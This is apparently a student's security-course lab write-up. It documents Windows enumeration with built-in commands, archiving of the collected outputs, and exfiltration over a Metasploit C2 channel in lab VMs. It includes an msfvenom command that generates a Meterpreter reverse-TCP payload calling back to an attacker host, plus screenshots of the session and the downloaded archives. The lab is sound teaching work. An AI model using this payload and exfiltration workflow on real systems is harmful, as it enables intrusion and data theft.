# SEC 335 - Week 4 - 09/19/2026

<h1> Task 1: Enumeration </h1>
<h3> Objective: Use LOLBins to enumerate host information. Save the output of each command to a separate file.

Find the native Windows command to run the commands below, some are likely from the LOLBins assignment. Run each command as the champuser account. Redirect output to files in C:\temp\ (create this folder if it doesn’t exist.). Save all the commands to a script (.bat or Powershell, your choice).

</h3>
<h2> Enumeration Command Outputs: </h2>

*************************************************************************************************************************************************
<div align="center">

PowerShell Script:

[enumeration.ps1](https://github.com/Christopher-Lavalette/SEC-335/blob/main/SEC-335_Week-4/sec-335_task_1_enumeration_lavalette/enumeration.ps1)

[README.txt](https://github.com/Christopher-Lavalette/SEC-335/blob/main/SEC-335_Week-4/sec-335_task_1_enumeration_lavalette/README.txt)

</div>

*************************************************************************************************************************************************

<h3> 1. Current user, groups, and privileges </h3>

``` cmd
whoami /all

```
[01-whoami.txt](https://github.com/Christopher-Lavalette/SEC-335/blob/main/SEC-335_Week-4/sec-335_task_1_enumeration_lavalette/01-whoami.txt)

<h3> 2. Running processes </h3>

``` cmd
tasklist /v
```
[02-tasklist.txt](https://github.com/Christopher-Lavalette/SEC-335/blob/main/SEC-335_Week-4/sec-335_task_1_enumeration_lavalette/02-tasklist.txt)

<h3> 3. Network connections and listening ports </h3>

``` cmd
netstat -ano
```

[03-netstat.txt](https://github.com/Christopher-Lavalette/SEC-335/blob/main/SEC-335_Week-4/sec-335_task_1_enumeration_lavalette/03-netstat.txt)

<h3> 4. Running services </h3>

``` cmd
Get-Service | Format-Table -AutoSize | Out-File "$Out\04-services.txt"
```
[04-services.txt](https://github.com/Christopher-Lavalette/SEC-335/blob/main/SEC-335_Week-4/sec-335_task_1_enumeration_lavalette/04-services.txt)

<h3> 5. Local user accounts </h3>

``` cmd
net user
```
[05-users.txt](https://github.com/Christopher-Lavalette/SEC-335/blob/main/SEC-335_Week-4/sec-335_task_1_enumeration_lavalette/05-users.txt)

<h3> 6. Local groups </h3>

``` cmd
net localgroup
```

[06-groups.txt](https://github.com/Christopher-Lavalette/SEC-335/blob/main/SEC-335_Week-4/sec-335_task_1_enumeration_lavalette/06-groups.txt)

<h3> 7. Administrators group members </h3>

``` cmd
net localgroup Administrators
```

[07-admins.txt](https://github.com/Christopher-Lavalette/SEC-335/blob/main/SEC-335_Week-4/sec-335_task_1_enumeration_lavalette/07-admins.txt)

<h3> 8. Network configuration </h3>

``` cmd
ipconfig /all
```

[08-ipconfig.txt](https://github.com/Christopher-Lavalette/SEC-335/blob/main/SEC-335_Week-4/sec-335_task_1_enumeration_lavalette/08-ipconfig.txt)

<h3> 9. Firewall configuration </h3>

``` cmd
netsh advfirewall show allprofiles
```

[09-firewall.txt](https://github.com/Christopher-Lavalette/SEC-335/blob/main/SEC-335_Week-4/sec-335_task_1_enumeration_lavalette/09-firewall.txt)

<h3> 10. ARP table </h3>

``` cmd
arp -a
```

[10-arp.txt](https://github.com/Christopher-Lavalette/SEC-335/blob/main/SEC-335_Week-4/sec-335_task_1_enumeration_lavalette/10-arp.txt)

<h3> 11. SMB sessions </h3>

``` cmd
net session
```

[11-smb-sessions.txt](https://github.com/Christopher-Lavalette/SEC-335/blob/main/SEC-335_Week-4/sec-335_task_1_enumeration_lavalette/11-smb-sessions.txt)

<h3> 12. System information </h3>

``` cmd
systeminfo
```

[12-systeminfo.txt](https://github.com/Christopher-Lavalette/SEC-335/blob/main/SEC-335_Week-4/sec-335_task_1_enumeration_lavalette/12-systeminfo.txt)

*************************************************************************************************************************************************

<div align="center">

PowerShell Script:

[enumeration.ps1](https://github.com/Christopher-Lavalette/SEC-335/blob/main/SEC-335_Week-4/sec-335_task_1_enumeration_lavalette/enumeration.ps1)

[README.txt](https://github.com/Christopher-Lavalette/SEC-335/blob/main/SEC-335_Week-4/sec-335_task_1_enumeration_lavalette/README.txt)

</div>

*************************************************************************************************************************************************

# Additional LOLBin Enumeration Commands

## 1. query user

### Command:

``` cmd
query user
``` 

`user` portion specifies that Windows should display information about user sessions.



Information gathered:
Displays users currently logged onto the Windows system, including session names, session IDs, and session state.

Attacker value:
An attacker can determine which users are currently active and potentially identify interesting or privileged sessions.

MITRE ATT&CK:
T1033 - System Owner/User Discovery


## 2. wmic process get name,processid

Command:

``` cmd
wmic process get name,processid
``` 

`process` specifies that WMIC should query Windows processes.

`get` specifies that information should be retrieved rather than modified.

`name,processid` specifies the two properties to display: the process name and its process ID (PID).



Information gathered:
Lists running processes and their process IDs.

Attacker value:
An attacker can identify running applications, security software, and processes that may be useful for further activity.

MITRE ATT&CK:
T1047 - Windows Management Instrumentation


## 3. net start

Command:

``` cmd
net start
``` 

`start` tells the `net` utility to display the Windows services that are currently running.



Information gathered:
Lists currently running Windows services.

Attacker value:
An attacker can identify services, security software, databases, and other applications running on the host.

MITRE ATT&CK:
T1007 - System Service Discovery


## 4. ipconfig /displaydns

Command:

``` cmd
ipconfig /displaydns
``` 

`/displaydns` tells `ipconfig` to display the contents of the Windows DNS resolver cache.



Information gathered:
Displays DNS information stored in the Windows DNS resolver cache.

Attacker value:
The cache can reveal domains recently accessed by the system and provide information about applications and network infrastructure.

MITRE ATT&CK:
T1016 - System Network Configuration Discovery


## 5. route print

Command:

``` cmd
route print
``` 

`print` tells the `route` utility to display the current IP routing table.



Information gathered:
Displays the Windows routing table.

Attacker value:
An attacker can identify reachable networks, gateways, and network interfaces to better understand the host's network position.

MITRE ATT&CK:
T1016 - System Network Configuration Discovery

<h3> Advisory Sources: </h3>

* [ACSC: PRC State-Sponsored Actors Compromise and Maintain Persistent Access to US Critical Infrastructure](https://www.cyber.gov.au/about-us/view-all-content/alerts-and-advisories/prc-state-sponsored-actors-compromise-and-maintain-persistent-access-us-critical-infrastructure)

* [NSA/CISA: Living off the Land - Reducing the Impact of Environment-Framing Techniques](https://media.defense.gov/2023/May/24/2003229517/-1/-1/0/CSA_Living_off_the_Land.PDF)

<h2> Enumeration Outputs Compression </h2>
Below is 4 compression methods being used, along with a screenshot of the compression commands in action, with the compressed files being accessible through links below.


<h2> PowerShell ZIP </h2>

```cmd
Compress-Archive
```

<img width="1207" height="715" alt="image" src="https://github.com/user-attachments/assets/b8850830-730c-465d-af7b-def36893b95a" />

************************************************************************************************************************************************* 

<div align="center">

[enumeration.zip](https://github.com/Christopher-Lavalette/SEC-335/blob/main/SEC-335_Week-4/enumeration.zip)

</div>

************************************************************************************************************************************************* 

<h2> PowerShell TAR (GZIP) </h2>

```cmd
powershell tar
```

<img width="1076" height="745" alt="image" src="https://github.com/user-attachments/assets/c5e363c2-1444-4d61-a8c5-9c9ee265b842" />

In this instance 


-c: Creates a new archive file. 


-z: Compresses the archive using Gzip.


-f: Specifies the filename of the target archive

-a: NOT USED in this instance, but could be used replacing -z to make a typical ZIP file instead of GZIP.

************************************************************************************************************************************************* 

<div align="center">

[enumeration.tar.gz](https://github.com/Christopher-Lavalette/SEC-335/blob/main/SEC-335_Week-4/enumeration.tar.gz)

</div>

************************************************************************************************************************************************* 

<h2> PowerShell 7ZIP </h2>

```cmd
powershell Compress-7Zip
```

<img width="1207" height="770" alt="image" src="https://github.com/user-attachments/assets/c2d80d56-b5c4-46b6-838c-34b13e21d2c5" />

************************************************************************************************************************************************* 
<div align="center">

[enumeration.7z](https://github.com/Christopher-Lavalette/SEC-335/blob/main/SEC-335_Week-4/enumeration.7z)

</div>

************************************************************************************************************************************************* 
<h2> PowerShell Makecab</h2>

```cmd
powershell makecab
```

<img width="989" height="845" alt="image" src="https://github.com/user-attachments/assets/c50d3265-f235-4818-bb26-a555181fd364" />

<img width="904" height="913" alt="image" src="https://github.com/user-attachments/assets/cac210c7-d60e-4b51-9c09-ba0116eb42f1" />

************************************************************************************************************************************************* 

<p align="center">
  <a href="https://github.com/Christopher-Lavalette/SEC-335/blob/main/SEC-335_Week-4/enumeration.cab">enumeration.cab</a>&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;
  <a href="https://github.com/Christopher-Lavalette/SEC-335/blob/main/SEC-335_Week-4/config.ddf">config.ddf</a>&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;
  <a href="https://github.com/Christopher-Lavalette/SEC-335/blob/main/SEC-335_Week-4/setup.inf">setup.inf</a>&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;
  <a href="https://github.com/Christopher-Lavalette/SEC-335/blob/main/SEC-335_Week-4/setup.rpt">setup.rpt</a>
</p>


************************************************************************************************************************************************* 


<h1> Task 2:  Exfiltration via C2 Channel </h1>

<h3> Screenshot of the Kali VM listening for a connection with the Windows VM. </h3>
<img width="1056" height="335" alt="image" src="https://github.com/user-attachments/assets/1267cc75-3772-4310-ba70-2e3f3ba24fb0" />

<h3> Command used on the Kali VM to create: "windows-payload.exe", which then needed to be downloaded on the Windows VM and opened. </h3>

```
bash

msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.0.17.34 LPORT=5555 -f exe -o ~/windows-payload.exe
```

<h3> Screenshot of the Kali VM successfully establishing a connection with the Windows VM after "windows-payload.exe" was opened. </h3>
<img width="1061" height="288" alt="image" src="https://github.com/user-attachments/assets/ba9f2173-362b-42d3-8164-21693ce8b30c" />

<h3> Screenshot showing the ability to interact with the session. </h3>
<img width="1379" height="524" alt="image" src="https://github.com/user-attachments/assets/7f16902f-23a0-4f31-8185-5813fbc8e436" />

<h3> Screenshot showing successful downloads of each archive </h3>
<img width="1178" height="856" alt="image" src="https://github.com/user-attachments/assets/fd23bfb1-2538-42e6-8409-5de915239942" />

<h3> Screenshot of the ls -la command on the Kali VM outside of the Metasploit terminal </h3>
<img width="993" height="647" alt="image" src="https://github.com/user-attachments/assets/484732c7-4f0b-445e-945f-ac967baaf78d" />

<h1> Task 3: Decompression & Hash Verifications </h1>


<h2> Original Hash </h2>
<img width="1324" height="804" alt="image" src="https://github.com/user-attachments/assets/a1268113-2cd4-4a9c-a8dd-39d390277136" />

<h2> ZIP Hash </h2>
<img width="1316" height="624" alt="image" src="https://github.com/user-attachments/assets/0ad5c6d2-5e26-48a6-81d6-04200d9e1adf" />

<h2> 7ZIP Hash </h2>
<img width="1424" height="502" alt="image" src="https://github.com/user-attachments/assets/3e3c613a-2797-4e30-a25c-1d7c4c304534" />

<h2> TAR (GZIP) Hash </h2>
<img width="1279" height="514" alt="image" src="https://github.com/user-attachments/assets/d7c35363-8a7e-442b-8246-2d4b87e3f42b" />

<h2> CAB Hash </h2>
<img width="1245" height="457" alt="image" src="https://github.com/user-attachments/assets/288ad6d2-19bc-4adb-8d58-699393c4fe75" />
<img width="741" height="591" alt="image" src="https://github.com/user-attachments/assets/a2f7389a-1e1c-47bc-a9b8-4d8abc481f98" />


<h1> Task 3: Video </h1>

All of the Requirements for Task 3 have been bundled into the one video listed below.

*************************************************************************************************************************************************


<p align="center"> <a href="https://www.youtube.com/watch?v=6vIU7ojCW2c"> <img src="https://img.youtube.com/vi/6vIU7ojCW2c/maxresdefault.jpg" alt="Watch the project demo on YouTube" width="800" /> </a> </p> <p align="center"> <strong> (You may need to manually change the video resolution) </strong> </p>



<div align="center">

[Link to Video](https://www.youtube.com/watch?v=6vIU7ojCW2c)

</div>


*************************************************************************************************************************************************

<h1> Task 3: Questions to Answer </h1>

<h3> Which archive format produced the smallest file? </h3>
<p> The archive format that produced the smallest file was 7zip, with a length of 11,743 compared to the next smallest produced file, 12,269. This is not surprising to me, as 7Zip is a very commonly used compression format for its practicality and effectivness. </p>

<h3> Which compression tool was easiest to use? </h3>
The easiest compression tool to use, for me, was the basic zip tool using the compress-archive command. The command was already preinstalled with Windows and is the most commonly used format, meaning it is very modular and accepted on practically any platform due to its position as the standard format. 


<h1> Task 4: Video </h1>

All of the Requirements for Task 4 have been bundled into the one video listed below.

*************************************************************************************************************************************************


<p align="center"> <a href="https://www.youtube.com/watch?v=YF-X5qJxtWI"> <img src="https://img.youtube.com/vi/YF-X5qJxtWI/maxresdefault.jpg" alt="Watch SEC 355 Staging and Exfiltration Task 4 Lavalette" width="800" /> </a> </p> <p align="center"> <strong> (You may need to manually change the video resolution) </strong> </p>



<div align="center">

[Link to Video](https://www.youtube.com/watch?v=YF-X5qJxtWI)

</div>


*************************************************************************************************************************************************